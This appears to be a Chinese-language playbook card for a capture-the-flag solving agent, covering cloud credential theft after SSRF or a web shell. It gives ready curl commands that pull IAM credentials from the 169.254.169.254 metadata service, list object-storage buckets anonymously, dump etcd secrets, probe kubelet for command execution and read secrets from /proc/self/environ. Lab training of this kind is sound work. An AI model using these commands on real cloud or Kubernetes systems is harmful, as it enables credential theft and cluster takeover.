# CD-229 云凭据链：IMDS / 对象存储 / OAuth 身份 / etcd

触发指纹：169.254.169.254 imds iam role s3 minio azurite oss bucket sts oauth devicecode etcd 2379 serviceaccount kubelet

- **触发条件**（CD-208 管「容器逃逸面」，本卡管「云凭据链」，两者不重复）
  - 端口/路径出现 `169.254.169.254`、`:9000`(MinIO)、`:10000`(Azurite)、`:2379`(etcd)、`:10250`(kubelet)；
  - 题面提到 OSS/S3/桶/STS/临时凭据/AAD/OAuth/device code/云函数；
  - 拿到 Web shell 或 SSRF 后，下一步该摸云凭据而不是继续打 Web。

- **判据（先确认能读到元数据，再顺着凭据链往下走）**
  1. IMDSv2 需要先 PUT 拿 token，v1 直接 GET：
     `curl -s -m 5 -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 300'`
     然后 `curl -s -m 5 -H "X-aws-ec2-metadata-token: $TOK" http://169.254.169.254/latest/meta-data/iam/security-credentials/`
  2. 临时凭据（AK/SK/Token）拿到后，**只在靶场内**用它列举桶与读对象：
     `aws --endpoint-url http://<minio>:9000 s3 ls s3://<bucket>`（或纯 curl + SigV4）
  3. 对象存储未鉴权是高频得分点：匿名 `GET /?list-type=2`、`/minio/health/live`、Azurite `?comp=list&restype=container`。
  4. OAuth/AAD：device-code 换 token 后必须解 JWT 核对 `aud` / `iss` / `exp`，别拿错租户的 token 打接口。
  5. etcd 未鉴权（2379）直接读 Secret：`curl -s -m 5 http://<host>:2379/v2/keys?recursive=true`
  6. kubelet 10250 匿名可执行：`curl -sk -m 5 https://<host>:10250/pods` → 有 `spec` 就能跑命令。

- **命令**
  - `curl -s -m 5 http://169.254.169.254/latest/meta-data/iam/info`
  - `curl -s -m 5 "http://<h>:9000/<bucket>/?list-type=2&max-keys=50"`
  - `python3 -c "import base64,json,sys;p=sys.argv[1].split('.')[1];p+='='*(-len(p)%4);print(json.loads(base64.urlsafe_b64decode(p)))" "$JWT"`

- **坑**
  - IMDSv1 被禁时（返回 401/超时）不要判死路，改走 v2 token；
  - 凭据可能只在**容器环境变量**里（只读靶场自己的 `/proc/self/environ`，不读宿主其它进程）；
  - 旗常在桶内文件、Secret、IAM 策略注释里，不在 Web 页面上；
  - 每拿下一层立刻存 `replay_<stage>_<host>.py` 并在 `add_node` 记清「谁签发给谁、有效期多久」。
